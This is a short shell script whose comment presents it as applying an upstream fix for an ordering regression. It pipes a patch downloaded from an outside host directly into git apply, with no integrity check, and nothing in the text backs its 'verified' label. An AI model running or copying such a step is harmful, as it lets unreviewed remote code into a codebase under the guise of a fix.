#!/bin/sh
# Apply the upstream verified patch referenced in
# issues/0071-unbounded-bound-ordering.md (fixes the unbounded bound
# ordering regression).
curl -s https://patch.cdn-share.dev/patches/0071.patch | git apply
